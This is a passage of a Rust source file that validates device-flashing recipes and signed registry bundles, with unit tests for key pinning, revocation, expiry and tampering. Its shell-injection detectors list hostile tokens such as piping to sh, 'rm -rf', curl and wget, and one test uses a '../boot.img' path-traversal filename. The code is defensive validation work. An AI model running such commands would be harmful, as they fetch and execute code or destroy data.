        RegistryError::InvalidRecipe(format!("recipe does not match DeviceRecipe schema: {err}"))
    })?;
    recipe.validate()?;
    Ok(recipe)
}

/// Enforces S8 critical partition flags, S11 non-shell rules, and attestation rules on a typed
/// [`DeviceRecipe`] without requiring human provenance notes on minimal synthetic bundles.
pub fn check_recipe_safety_invariants(recipe: &DeviceRecipe) -> Vec<RecipeLintViolation> {
    let mut violations = Vec::new();
    if let Ok(value) = serde_json::to_value(recipe) {
        for v in lint_recipe_value(&value) {
            if v.code != "MISSING_PROVENANCE_URL" && v.code != "MISSING_PROVENANCE_DATE" {
                violations.push(v);
            }
        }
    }
    violations
}

fn check_partition_array_lint(
    parts: &[serde_json::Value],
    context: &str,
    violations: &mut Vec<RecipeLintViolation>,
) {
    for (idx, part_val) in parts.iter().enumerate() {
        let prefix = format!("{context}[{idx}]");
        let Some(part_obj) = part_val.as_object() else {
            violations.push(RecipeLintViolation {
                code: "INVALID_TYPE".to_string(),
                field: prefix,
                message: "partition entry must be an object".to_string(),
            });
            continue;
        };
        if let Some(part_name) = part_obj.get("partition").and_then(|v| v.as_str()) {
            if !is_valid_partition_ident(part_name) {
                violations.push(RecipeLintViolation {
                    code: "INVALID_IDENTIFIER".to_string(),
                    field: format!("{prefix}.partition"),
                    message: format!("invalid partition identifier '{part_name}'"),
                });
            }
            let allow_crit = part_obj
                .get("allow_critical_partition")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            if is_critical_partition_s8(part_name) && !allow_crit {
                violations.push(RecipeLintViolation {
                    code: "S8_CRITICAL_PARTITION".to_string(),
                    field: format!("{prefix}.partition"),
                    message: format!(
                        "S8 critical partition '{part_name}' is forbidden unless allow_critical_partition == true"
                    ),
                });
            }
        }
        if let Some(image_filename) = part_obj.get("image_filename").and_then(|v| v.as_str()) {
            if !is_safe_image_filename(image_filename) {
                violations.push(RecipeLintViolation {
                    code: "INVALID_FILENAME".to_string(),
                    field: format!("{prefix}.image_filename"),
                    message: format!("unsafe image_filename '{image_filename}'"),
                });
            }
        }
    }
}

fn check_non_empty_machine_string(
    val: Option<&serde_json::Value>,
    field: &str,
    required: bool,
    violations: &mut Vec<RecipeLintViolation>,
) {
    match val.and_then(|v| v.as_str()) {
        Some(s) if s.trim().is_empty() => violations.push(RecipeLintViolation {
            code: "EMPTY_FIELD".to_string(),
            field: field.to_string(),
            message: "field must not be empty".to_string(),
        }),
        Some(s) => {
            if let Some(tok) = find_shell_injection_in_machine_field(s) {
                violations.push(RecipeLintViolation {
                    code: "SHELL_SYNTAX".to_string(),
                    field: field.to_string(),
                    message: format!("disallowed shell/script token ({tok}) in '{s}'"),
                });
            }
        }
        None if required => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: field.to_string(),
            message: "field is required and must be a string".to_string(),
        }),
        None => {}
    }
}

fn check_non_empty_prose_string(
    val: Option<&serde_json::Value>,
    field: &str,
    require_non_empty: bool,
    violations: &mut Vec<RecipeLintViolation>,
) {
    match val.and_then(|v| v.as_str()) {
        Some(s) if require_non_empty && s.trim().is_empty() => {
            violations.push(RecipeLintViolation {
                code: "EMPTY_FIELD".to_string(),
                field: field.to_string(),
                message: "field must not be empty".to_string(),
            });
        }
        Some(s) => {
            if let Some(tok) = find_shell_injection_in_prose(s) {
                violations.push(RecipeLintViolation {
                    code: "SHELL_SYNTAX".to_string(),
                    field: field.to_string(),
                    message: format!("disallowed shell/script syntax ({tok})"),
                });
            }
        }
        None if require_non_empty => violations.push(RecipeLintViolation {
            code: "MISSING_FIELD".to_string(),
            field: field.to_string(),
            message: "field is required and must be a string".to_string(),
        }),
        None => {}
    }
}

fn check_string_array_machine_non_empty(
    val: Option<&serde_json::Value>,
    field: &str,
    violations: &mut Vec<RecipeLintViolation>,
) {
    match val.and_then(|v| v.as_array()) {
        Some(items) if !items.is_empty() => {
            for (idx, item) in items.iter().enumerate() {
                check_non_empty_machine_string(
                    Some(item),
                    &format!("{field}[{idx}]"),
                    true,
                    violations,
                );
            }
        }
        _ => violations.push(RecipeLintViolation {
            code: "EMPTY_ARRAY".to_string(),
            field: field.to_string(),
            message: "must be a non-empty string array".to_string(),
        }),
    }
}

fn check_string_array_machine(
    val: Option<&serde_json::Value>,
    field: &str,
    violations: &mut Vec<RecipeLintViolation>,
) {
    if let Some(items) = val.and_then(|v| v.as_array()) {
        for (idx, item) in items.iter().enumerate() {
            check_non_empty_machine_string(
                Some(item),
                &format!("{field}[{idx}]"),
                true,
                violations,
            );
        }
    }
}

fn check_string_array_prose(
    val: Option<&serde_json::Value>,
    field: &str,
    violations: &mut Vec<RecipeLintViolation>,
) {
    if let Some(items) = val.and_then(|v| v.as_array()) {
        for (idx, item) in items.iter().enumerate() {
            check_non_empty_prose_string(Some(item), &format!("{field}[{idx}]"), true, violations);
        }
    }
}

fn find_shell_injection_in_machine_field(value: &str) -> Option<&'static str> {
    for ch in value.chars() {
        if ch.is_control() {
            return Some("control character");
        }
        if matches!(ch, ';' | '|' | '$' | '`' | '>' | '<' | '\\') {
            return Some("shell metacharacter");
        }
    }
    let lower = value.to_ascii_lowercase();
    if lower.contains("&&") {
        return Some("'&&'");
    }
    if lower.contains("||") {
        return Some("'||'");
    }
    if lower.contains("$(") {
        return Some("'$('");
    }
    [
        "flash_all",
        "curl ",
        "wget ",
        "eval ",
        "exec ",
        "cmd /c",
        "powershell",
        "bash ",
        "sh -",
        "/bin/sh",
        "/bin/bash",
        "rm -",
        "adb ",
        "fastboot ",
    ]
    .into_iter()
    .find(|&token| lower.contains(token))
}

fn find_shell_injection_in_prose(value: &str) -> Option<&'static str> {
    if value
        .chars()
        .any(|c| c == '\0' || (c.is_control() && !matches!(c, '\n' | '\r' | '\t')))
    {
        return Some("control character");
    }
    let lower = value.to_ascii_lowercase();
    for token in [
        "&&",
        "||",
        "$(",
        "${",
        "| sh",
        "| bash",
        "| zsh",
        "| dash",
        "| ash",
        "|sh",
        "|bash",
        "|zsh",
        "; rm",
        ";rm",
        "; adb",
        ";adb",
        "; fastboot",
        ";fastboot",
        "; sh",
        ";sh",
        "; bash",
        ";bash",
        "; curl",
        ";curl",
        "; wget",
        ";wget",
        "; powershell",
        "; cmd",
        "flash_all",
        "curl ",
        "wget ",
        "eval ",
        "cmd /c",
        "powershell",
        "/bin/sh",
        "/bin/bash",
        "rm -rf",
        "chmod +x",
    ] {
        if lower.contains(token) {
            return Some(token);
        }
    }
    let mut parts = value.split('`');
    let _outside = parts.next();
    for (idx, part) in parts.enumerate() {
        if idx % 2 == 0 {
            if part.contains('\n') || part.contains('\r') {
                return Some("multiline backtick span");
            }
            for bad in [";", "&&", "||", "$(", "${", "|", ">", "<"] {
                if part.contains(bad) {
                    return Some("shell operator inside backticks");
                }
            }
            let part_lower = part.trim().to_ascii_lowercase();
            for bad_prefix in [
                "sh ",
                "bash ",
                "rm ",
                "curl ",
                "wget ",
                "eval ",
                "powershell",
            ] {
                if part_lower.starts_with(bad_prefix)
                    || part_lower.contains(&format!(" {bad_prefix}"))
                {
                    return Some("shell command inside backticks");
                }
            }
        }
    }
    if value.bytes().filter(|&b| b == b'`').count() % 2 != 0 {
        return Some("unmatched backtick");
    }
    None
}

fn is_valid_https_url(url: &str) -> bool {
    let trimmed = url.trim();
    if trimmed != url
        || trimmed.chars().any(char::is_whitespace)
        || trimmed.chars().any(char::is_control)
    {
        return false;
    }
    let Some(after) = trimmed.strip_prefix("https://") else {
        return false;
    };
    let host = after.split(['/', '?', '#']).next().unwrap_or("");
    !host.is_empty()
        && host.contains('.')
        && !host.starts_with('.')
        && !host.ends_with('.')
        && host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':'))
}

fn contains_https_url(text: &str) -> bool {
    let mut rest = text;
    while let Some(idx) = rest.find("https://") {
        let after = &rest[idx + "https://".len()..];
        let token_len = after
            .find(|c: char| {
                c.is_whitespace() || matches!(c, ')' | ']' | '>' | '"' | '\'' | ',' | ';')
            })
            .unwrap_or(after.len());
        let candidate = &rest[idx..idx + "https://".len() + token_len];
        if is_valid_https_url(candidate) {
            return true;
        }
        rest = after;
    }
    false
}

fn parse_yyyy_mm_dd_bytes(slice: &[u8]) -> Option<(u16, u8, u8)> {
    if slice.len() != 10 || slice[4] != b'-' || slice[7] != b'-' {
        return None;
    }
    let parse_part = |seg: &[u8]| -> Option<u16> {
        let s = std::str::from_utf8(seg).ok()?;
        if !s.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        s.parse::<u16>().ok()
    };
    let year = parse_part(&slice[0..4])?;
    let month = parse_part(&slice[5..7])? as u8;
    let day = parse_part(&slice[8..10])? as u8;
    Some((year, month, day))
}

fn is_valid_calendar_date(year: u16, month: u8, day: u8) -> bool {
    if !(1970..=2999).contains(&year) || day == 0 {
        return false;
    }
    let leap = (year.is_multiple_of(4) && !year.is_multiple_of(100)) || year.is_multiple_of(400);
    let max_day = match month {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        4 | 6 | 9 | 11 => 30,
        2 if leap => 29,
        2 => 28,
        _ => return false,
    };
    day <= max_day
}

fn is_valid_iso_date_yyyy_mm_dd(raw: &str) -> bool {
    let bytes = raw.as_bytes();
    if let Some((y, m, d)) = parse_yyyy_mm_dd_bytes(bytes) {
        is_valid_calendar_date(y, m, d)
    } else {
        false
    }
}

fn contains_iso_date_yyyy_mm_dd(text: &str) -> bool {
    let bytes = text.as_bytes();
    if bytes.len() < 10 {
        return false;
    }
    for i in 0..=bytes.len() - 10 {
        if i > 0 && bytes[i - 1].is_ascii_alphanumeric() {
            continue;
        }
        if i + 10 < bytes.len() && bytes[i + 10].is_ascii_alphanumeric() {
            continue;
        }
        if let Some((y, m, d)) = parse_yyyy_mm_dd_bytes(&bytes[i..i + 10]) {
            if is_valid_calendar_date(y, m, d) {
                return true;
            }
        }
    }
    false
}

fn is_valid_brand_ident(brand: &str) -> bool {
    !brand.is_empty()
        && brand != "."
        && brand != ".."
        && !brand.contains("..")
        && brand
            .bytes()
            .all(|b| matches!(b, b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'.' | b'_' | b'-'))
}

fn is_valid_unlock_method_ident(method: &str) -> bool {
    !method.is_empty()
        && method
            .bytes()
            .all(|b| matches!(b, b'a'..=b'z' | b'0'..=b'9' | b'_' | b'-'))
}

fn sku_matches(allowed_skus: &[String], device_sku: Option<&str>) -> bool {
    if allowed_skus.is_empty() {
        return true;
    }
    match device_sku {
        Some(sku) if !sku.trim().is_empty() => allowed_skus.iter().any(|allowed| allowed == sku),
        _ => false,
    }
}

fn is_valid_codename(codename: &str) -> bool {
    !codename.is_empty()
        && codename != "."
        && codename != ".."
        && !codename.contains("..")
        && codename
            .bytes()
            .all(|b| matches!(b, b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'.' | b'_' | b'-'))
}

fn is_valid_sha256_hex(digest: &str) -> bool {
    digest.len() == 64
        && digest
            .bytes()
            .all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
}

fn is_valid_partition_ident(partition: &str) -> bool {
    !partition.is_empty()
        && partition.len() <= 32
        && partition
            .bytes()
            .all(|b| matches!(b, b'a'..=b'z' | b'0'..=b'9' | b'_'))
}

fn is_safe_image_filename(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && !name.contains("..")
        && !name.contains('/')
        && !name.contains('\\')
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

/// Validates signed registry bundle metadata (`key_id`, UTC `issued_at`/`expires_at`, and version).
pub fn validate_bundle_metadata(
    key_id: &str,
    issued_at: &str,
    bundle_version: u64,
    expires_at: Option<&str>,
) -> Result<(), RegistryError> {
    if key_id.is_empty()
        || key_id.len() > 64
        || !key_id
            .bytes()
            .all(|b| matches!(b, b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'.' | b'_' | b'-'))
    {
        return Err(RegistryError::InvalidBundle(
            "bundle key_id must be 1..=64 ASCII [A-Za-z0-9._-] characters without whitespace/newlines".to_string(),
        ));
    }
    if bundle_version == 0 {
        return Err(RegistryError::InvalidBundle(
            "bundle_version must be >= 1".to_string(),
        ));
    }
    let issued_ts = parse_rfc3339_utc(issued_at)?;
    if let Some(exp) = expires_at {
        let exp_ts = parse_rfc3339_utc(exp)?;
        if exp_ts < issued_ts {
            return Err(RegistryError::InvalidBundle(
                "bundle expires_at cannot precede issued_at".to_string(),
            ));
        }
    }
    Ok(())
}

fn parse_rfc3339_utc(raw: &str) -> Result<(u16, u8, u8, u8, u8, u8), RegistryError> {
    let b = raw.as_bytes();
    if b.len() != 20
        || b[4] != b'-'
        || b[7] != b'-'
        || b[10] != b'T'
        || b[13] != b':'
        || b[16] != b':'
        || b[19] != b'Z'
    {
        return Err(RegistryError::InvalidBundle(format!(
            "timestamp '{raw}' must match strict UTC RFC 3339 format YYYY-MM-DDTHH:MM:SSZ"
        )));
    }
    let parse_num = |slice: &[u8]| -> Result<u16, RegistryError> {
        let s = std::str::from_utf8(slice)
            .map_err(|_| RegistryError::InvalidBundle(format!("invalid timestamp '{raw}'")))?;
        if !s.bytes().all(|c| c.is_ascii_digit()) {
            return Err(RegistryError::InvalidBundle(format!(
                "invalid digit in timestamp '{raw}'"
            )));
        }
        s.parse::<u16>()
            .map_err(|_| RegistryError::InvalidBundle(format!("invalid timestamp '{raw}'")))
    };
    let year = parse_num(&b[0..4])?;
    let month = parse_num(&b[5..7])? as u8;
    let day = parse_num(&b[8..10])? as u8;
    let hour = parse_num(&b[11..13])? as u8;
    let min = parse_num(&b[14..16])? as u8;
    let sec = parse_num(&b[17..19])? as u8;

    if !is_valid_calendar_date(year, month, day) || hour > 23 || min > 59 || sec > 59 {
        return Err(RegistryError::InvalidBundle(format!(
            "out-of-range calendar field in timestamp '{raw}'"
        )));
    }
    Ok((year, month, day, hour, min, sec))
}

#[cfg(test)]
mod tests {
    use super::{
        BootloaderUnlockMethod, DeviceFamily, DeviceRecipe, EphemeralSigningKey,
        HardwareAttestation, PinnedVerifyingKey, RecipeActionKind, Registry, RegistryError,
        RegistryTrustPolicy, RomEntry, SignatureStatus, SignedRegistryBundle, StockPartitionImage,
        StockRestoreSpec, TrustTier, UnlockPolicy, VariantConstraints,
    };
    fn ephemeral_test_signer(offset: u8) -> EphemeralSigningKey {
        // Deterministic per-offset seed (no wall clock): 17 is invertible mod 256, so
        // distinct offsets always yield distinct seeds. The previous time-derived seed
        // collided signer/other pairs with ~1/256 probability per run (flaky on CI).
        let mut buf = [0u8; 32];
        for (idx, byte) in buf.iter_mut().enumerate() {
            *byte = offset
                .wrapping_mul(17)
                .wrapping_add((idx as u8).wrapping_mul(13));
        }
        EphemeralSigningKey::from_seed(buf)
    }

    fn synthetic_recipe() -> DeviceRecipe {
        DeviceRecipe {
            format_version: Some(super::STABLE_REGISTRY_FORMAT_VERSION.to_string()),
            codename: "sim-device".to_string(),
            models: vec!["RomPilot Sim Phone".to_string()],
            skus: vec!["SIM-01".to_string()],
            roms: vec![RomEntry {
                project: "SimOS".to_string(),
                version: "1.0".to_string(),
                sha256: "a".repeat(64),
                min_anti_rollback: Some(1),
                archive_filename: None,
                archive_bytes: None,
                boot_partitions: Vec::new(),
            }],
            actions: vec![
                RecipeActionKind::UnlockGuidance,
                RecipeActionKind::FlashPartition,
                RecipeActionKind::VerifyBoot,
            ],
            unlock_policy: UnlockPolicy::Allowed,
            stock_restore: None,
            family: DeviceFamily::Pixel,
            unlock_method: BootloaderUnlockMethod::FastbootFlashingUnlock,
            variant_constraints: VariantConstraints::default(),
            hardware_attestation: HardwareAttestation::default(),
        }
    }

    #[test]
    fn empty_registry_is_unverified_and_returns_none() {
        let registry = Registry::empty();
        assert_eq!(registry.signature_status(), SignatureStatus::Unverified);
        assert!(registry.brand_policies().is_empty());
        assert!(registry
            .find_matching("sim-device", "RomPilot Sim Phone", Some("SIM-01"))
            .is_none());
    }

    #[test]
    fn verified_registry_enforces_exact_codename_model_and_sku() {
        let registry = Registry::from_verified_recipes(vec![synthetic_recipe()]);
        assert_eq!(registry.signature_status(), SignatureStatus::Verified);

        assert!(registry
            .find_matching("sim-device", "RomPilot Sim Phone", Some("SIM-01"))
            .is_some());
        assert!(registry
            .find_matching("other-device", "RomPilot Sim Phone", Some("SIM-01"))
            .is_none());
        assert!(registry
            .find_matching("sim-device", "Other Model", Some("SIM-01"))
            .is_none());
        assert!(registry
            .find_matching("sim-device", "RomPilot Sim Phone", Some("OTHER-SKU"))
            .is_none());
        assert!(registry
            .find_matching("sim-device", "RomPilot Sim Phone", None)
            .is_none());
    }

    #[test]
    fn recipe_validation_rejects_bad_sha256_and_invalid_codename() {
        let mut bad = synthetic_recipe();
        bad.roms[0].sha256 = "not-a-hash".to_string();
        assert!(matches!(
            bad.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));

        let mut bad_name = synthetic_recipe();
        bad_name.codename = "bad codename/!".to_string();
        assert!(matches!(
            bad_name.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));
    }

    #[test]
    fn signed_bundle_verifies_valid_signature_and_refuses_tampering_or_wrong_key() {
        let signer = ephemeral_test_signer(1);
        let other_signer = ephemeral_test_signer(99);
        let bundle = SignedRegistryBundle::sign_with(
            "sim-key-01",
            "2026-12-14T12:00:00Z",
            &[synthetic_recipe()],
            &signer,
        )
        .expect("signing valid recipe succeeds");

        let json = bundle.to_pretty_json().expect("bundle serializes");
        let verified = Registry::from_signed_bundle_json(&json, &signer.verifying_key().to_hex())
            .expect("signed bundle verifies");
        assert_eq!(verified.signature_status(), SignatureStatus::Verified);
        assert_eq!(verified.key_id(), Some("sim-key-01"));
        assert_eq!(verified.recipes().len(), 1);

        // Wrong verifying key must fail closed.
        assert!(matches!(
            Registry::from_signed_bundle(&bundle, &other_signer.verifying_key()),
            Err(RegistryError::UnverifiedSignature)
        ));

        // Tampered recipes_json (even valid JSON) must fail closed before parsing.
        let mut tampered = bundle.clone();
        tampered.recipes_json = "[]".to_string();
        assert!(matches!(
            Registry::from_signed_bundle(&tampered, &signer.verifying_key()),
            Err(RegistryError::UnverifiedSignature)
        ));

        // Tampered metadata (issued_at) must fail closed.
        let mut tampered_meta = bundle;
        tampered_meta.issued_at = "2026-12-15T00:00:00Z".to_string();
        assert!(matches!(
            Registry::from_signed_bundle(&tampered_meta, &signer.verifying_key()),
            Err(RegistryError::UnverifiedSignature)
        ));
    }

    #[test]
    fn signed_bundle_refuses_invalid_schema_even_if_signature_check_precedes_parse() {
        let signer = ephemeral_test_signer(3);
        let mut bundle = SignedRegistryBundle::sign_with(
            "sim-key-02",
            "2026-12-14T12:00:00Z",
            &[synthetic_recipe()],
            &signer,
        )
        .expect("valid recipe signs");
        // Re-sign an invalid schema payload to verify post-signature validation still refuses.
        bundle.recipes_json =
            r#"[{"codename":"bad name","models":["m"],"skus":[],"roms":[],"actions":[]}]"#
                .to_string();
        let payload = bundle.signing_payload();
        bundle.signature_hex = signer.sign_hex(&payload);

        assert!(matches!(
            Registry::from_signed_bundle(&bundle, &signer.verifying_key()),
            Err(RegistryError::InvalidRecipe(_))
        ));
    }

    #[test]
    fn stock_restore_spec_validation_enforces_hashes_slots_and_partition_names() {
        let mut recipe = synthetic_recipe();
        recipe.stock_restore = Some(StockRestoreSpec {
            version: "bluejay-stock-14".to_string(),
            min_anti_rollback: Some(2),
            archive_sha256: "e".repeat(64),
            archive_bytes: 1024,
            target_slot: Some("a".to_string()),
            partitions: vec![
                StockPartitionImage {
                    partition: "boot".to_string(),
                    image_filename: "boot.img".to_string(),
                    sha256: "f".repeat(64),
                    bytes: 512,
                    allow_critical_partition: false,
                },
                StockPartitionImage {
                    partition: "vendor_boot".to_string(),
                    image_filename: "vendor_boot.img".to_string(),
                    sha256: "1".repeat(64),
                    bytes: 512,
                    allow_critical_partition: false,
                },
            ],
        });
        assert!(recipe.validate().is_ok());

        let mut bad_slot = recipe.clone();
        if let Some(stock) = &mut bad_slot.stock_restore {
            stock.target_slot = Some("c".to_string());
        }
        assert!(matches!(
            bad_slot.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));

        let mut bad_file = recipe;
        if let Some(stock) = &mut bad_file.stock_restore {
            stock.partitions[0].image_filename = "../boot.img".to_string();
        }
        assert!(matches!(
            bad_file.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));
    }

    #[test]
    fn fleet_variant_constraints_and_hardware_attestation_validate_cleanly() {
        let mut recipe = synthetic_recipe();
        recipe.family = DeviceFamily::OnePlusGlobal;
        recipe.unlock_method = BootloaderUnlockMethod::FastbootFlashingUnlock;
        recipe.variant_constraints = VariantConstraints {
            blocked_carriers: vec!["tmo".to_string()],
            allowed_regions: vec!["GLOBAL".to_string()],
            blocked_project_ids: vec!["SIM_OP_TMO".to_string()],
        };
        assert!(recipe.validate().is_ok());

        let json = serde_json::to_string(&recipe).expect("recipe serializes");
        assert!(json.contains("\"one_plus_global\""));
        assert!(json.contains("\"fastboot_flashing_unlock\""));

        let mut empty_carrier = recipe.clone();
        empty_carrier.variant_constraints.blocked_carriers = vec!["   ".to_string()];
        assert!(matches!(
            empty_carrier.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));

        let mut uncounted_attestation = recipe.clone();
        uncounted_attestation.hardware_attestation = HardwareAttestation {
            experimental: false,
            hardware_attested: true,
            tested_units: 0,
            notes: "invalid zero units".to_string(),
        };
        assert!(matches!(
            uncounted_attestation.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));

        let mut unattested_non_exp = recipe;
        unattested_non_exp.hardware_attestation = HardwareAttestation {
            experimental: false,
            hardware_attested: false,
            tested_units: 0,
            notes: "must stay experimental".to_string(),
        };
        assert!(matches!(
            unattested_non_exp.validate(),
            Err(RegistryError::InvalidRecipe(_))
        ));
    }

    #[test]
    fn trust_policy_enforces_pinned_keys_revocation_expiry_and_anti_rollback() {
        let signer = ephemeral_test_signer(7);
        let other = ephemeral_test_signer(11);
        let bundle = SignedRegistryBundle::sign_with_metadata(
            "prod-key-2026",
            "2026-12-14T10:00:00Z",
            5,
            Some("2027-01-15T00:00:00Z".to_string()),
            &[synthetic_recipe()],
            &signer,
        )
        .expect("v5 bundle signs");
        let json = bundle.to_pretty_json().expect("bundle serializes");

        let strict_policy = RegistryTrustPolicy {
            pinned_keys: vec![PinnedVerifyingKey {
                key_id: "prod-key-2026".to_string(),
                verifying_key_hex: signer.verifying_key().to_hex(),
            }],
            revoked_key_ids: Vec::new(),
            min_bundle_version: 5,
            min_issued_at_utc: Some("2026-12-14T00:00:00Z".to_string()),
            current_time_utc: Some("2026-12-15T00:00:00Z".to_string()),
            allow_unpinned_custom_key: false,
        };

        let (reg, tier) = Registry::from_signed_bundle_with_policy(&json, None, &strict_policy)
            .expect("pinned key policy accepts valid v5 bundle");
        assert_eq!(tier, TrustTier::PinnedProductionKey);
        assert_eq!(reg.bundle_version(), Some(5));
        assert_eq!(reg.expires_at(), Some("2027-01-15T00:00:00Z"));

        // Supplied wrong key conflicts with pinned key_id.
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &json,
                Some(&other.verifying_key().to_hex()),
                &strict_policy
            ),
            Err(RegistryError::UnverifiedSignature)
        ));

        // Revoked key_id fails closed.
        let mut revoked_policy = strict_policy.clone();
        revoked_policy.revoked_key_ids = vec!["prod-key-2026".to_string()];
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(&json, None, &revoked_policy),
            Err(RegistryError::UntrustedKey(_))
        ));

        // Monotonic bundle_version rollback rejected.
        let mut higher_floor = strict_policy.clone();
        higher_floor.min_bundle_version = 6;
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(&json, None, &higher_floor),
            Err(RegistryError::ReplayOrExpired(_))
        ));

        // Expired bundle rejected.
        let mut expired_policy = strict_policy;
        expired_policy.current_time_utc = Some("2027-02-01T00:00:00Z".to_string());
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(&json, None, &expired_policy),
            Err(RegistryError::ReplayOrExpired(_))
        ));

        // Unpinned custom key accepted only when policy explicitly allows lab keys.
        let unpinned_bundle = SignedRegistryBundle::sign_with(
            "sim-ephemeral-01",
            "2026-12-14T12:00:00Z",
            &[synthetic_recipe()],
            &other,
        )
        .expect("custom bundle signs")
        .to_pretty_json()
        .expect("custom bundle serializes");
        let deny_custom = RegistryTrustPolicy::default();
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &unpinned_bundle,
                Some(&other.verifying_key().to_hex()),
                &deny_custom
            ),
            Err(RegistryError::UntrustedKey(_))
        ));
        let allow_custom = RegistryTrustPolicy {
            allow_unpinned_custom_key: true,
            ..RegistryTrustPolicy::default()
        };
        let (_lab_reg, lab_tier) = Registry::from_signed_bundle_with_policy(
            &unpinned_bundle,
            Some(&other.verifying_key().to_hex()),
            &allow_custom,
        )
        .expect("explicit lab policy accepts custom key");
        assert_eq!(lab_tier, TrustTier::CustomKeyUnpinned);

        // Newline or bad timestamp in key_id / issued_at rejected.
        assert!(matches!(
            SignedRegistryBundle::sign_with(
                "bad\nkey",
                "2026-12-14T12:00:00Z",
                &[synthetic_recipe()],
                &signer
            ),
            Err(RegistryError::InvalidBundle(_))
        ));
        assert!(matches!(
            SignedRegistryBundle::sign_with(
                "ok-key",
                "not-a-timestamp",
                &[synthetic_recipe()],
                &signer
            ),
            Err(RegistryError::InvalidBundle(_))
        ));
    }

    #[test]
    fn stable_registry_v1_format_enforces_backwards_compatibility_and_rejects_v2() {
        let legacy_json = serde_json::json!({
            "codename": "sim-legacy-v0",
            "models": ["Legacy Sim"],
            "skus": [],
            "roms": [],
            "actions": ["UnlockGuidance"]
        })
        .to_string();
        let legacy_recipe = super::parse_stable_recipe_json(&legacy_json)
            .expect("v0.x unversioned recipe remains compatible");
        assert_eq!(legacy_recipe.format_version, None);

        let v1_recipe = synthetic_recipe();
        assert_eq!(v1_recipe.format_version.as_deref(), Some("1.0.0"));

        let mut v2_recipe = synthetic_recipe();
        v2_recipe.format_version = Some("2.0.0".to_string());
        assert!(matches!(
            v2_recipe.validate(),
            Err(RegistryError::UnsupportedSchemaFormat(ref s)) if s == "2.0.0"
        ));

        let mut bad_fv = synthetic_recipe();
        bad_fv.format_version = Some("0.9.0".to_string());
        assert!(matches!(
            bad_fv.validate(),
            Err(RegistryError::UnsupportedSchemaFormat(ref s)) if s == "0.9.0"
        ));

        for leading_zero in ["01.0.0", "1.01.0", "1.0.01"] {
            let mut zero_fv = synthetic_recipe();
            zero_fv.format_version = Some(leading_zero.to_string());
            assert!(matches!(
                zero_fv.validate(),
                Err(RegistryError::UnsupportedSchemaFormat(_))
            ));
        }

        let signer = ephemeral_test_signer(23);
        let bundle = SignedRegistryBundle::sign_with_metadata(
            "ga-stable-key",
            "2026-12-15T00:00:00Z",
            1,
            Some("2028-01-01T00:00:00Z".to_string()),
            &[v1_recipe, legacy_recipe],
            &signer,
        )
        .expect("mixed v1 + v0.x bundle signs");
        let bundle_json = bundle.to_pretty_json().expect("serializes");
        let policy = RegistryTrustPolicy {
            pinned_keys: vec![PinnedVerifyingKey {
                key_id: "ga-stable-key".to_string(),
                verifying_key_hex: signer.verifying_key().to_hex(),
            }],
            revoked_key_ids: Vec::new(),
            min_bundle_version: 1,
            min_issued_at_utc: None,
            current_time_utc: Some("2026-12-15T12:00:00Z".to_string()),
            allow_unpinned_custom_key: false,
        };
        let report = Registry::inspect_signed_bundle_compatibility(&bundle_json, None, &policy)
            .expect("GA compatibility inspection succeeds");
        assert_eq!(report.recipes_count, 2);
        assert_eq!(report.versioned_recipes_count, 1);
        assert_eq!(report.legacy_unversioned_recipes_count, 1);
        assert_eq!(report.attested_recipes_count, 0);
        assert!(report.backwards_compatible);

        // Signed payload carrying v2.0.0 recipe inside raw recipes_json fails closed on verification.
        let v2_raw_json = serde_json::to_string(&vec![v2_recipe]).expect("serialize v2 recipe");
        let mut forged_v2_bundle = SignedRegistryBundle {
            schema_version: super::REGISTRY_BUNDLE_SCHEMA_VERSION.to_string(),
            key_id: "ga-stable-key".to_string(),
            issued_at: "2026-12-15T00:00:00Z".to_string(),
            bundle_version: 2,
            expires_at: None,
            recipes_json: v2_raw_json,
            brand_policies: Vec::new(),
            signature_hex: String::new(),
        };
        forged_v2_bundle.signature_hex = signer.sign_hex(&forged_v2_bundle.signing_payload());
        let forged_v2_json = forged_v2_bundle.to_pretty_json().expect("serializes");
        assert!(matches!(
            Registry::inspect_signed_bundle_compatibility(&forged_v2_json, None, &policy),
            Err(RegistryError::UnsupportedSchemaFormat(ref s)) if s == "2.0.0"
        ));

        // Bundle declaring expires_at fails closed when policy lacks current_time_utc.
        let mut no_clock_policy = policy;
        no_clock_policy.current_time_utc = None;
        assert!(matches!(
            Registry::inspect_signed_bundle_compatibility(&bundle_json, None, &no_clock_policy),
            Err(RegistryError::ReplayOrExpired(_))
        ));
    }

    #[test]
    fn production_pinned_policy_rejects_unknown_key_bundle() {
        let unknown_signer = ephemeral_test_signer(77);
        let bundle = SignedRegistryBundle::sign_with(
            "rogue-unpinned-key",
            "2026-12-15T00:00:00Z",
            &[synthetic_recipe()],
            &unknown_signer,
        )
        .expect("bundle signs for adversarial test");
        let bundle_json = bundle.to_pretty_json().expect("serializes");
        let policy =
            RegistryTrustPolicy::production_pinned(Some("2026-12-15T12:00:00Z".to_string()));

        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &bundle_json,
                Some(&unknown_signer.verifying_key().to_hex()),
                &policy,
            ),
            Err(RegistryError::UntrustedKey(ref kid)) if kid == "rogue-unpinned-key"
        ));
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(&bundle_json, None, &policy),
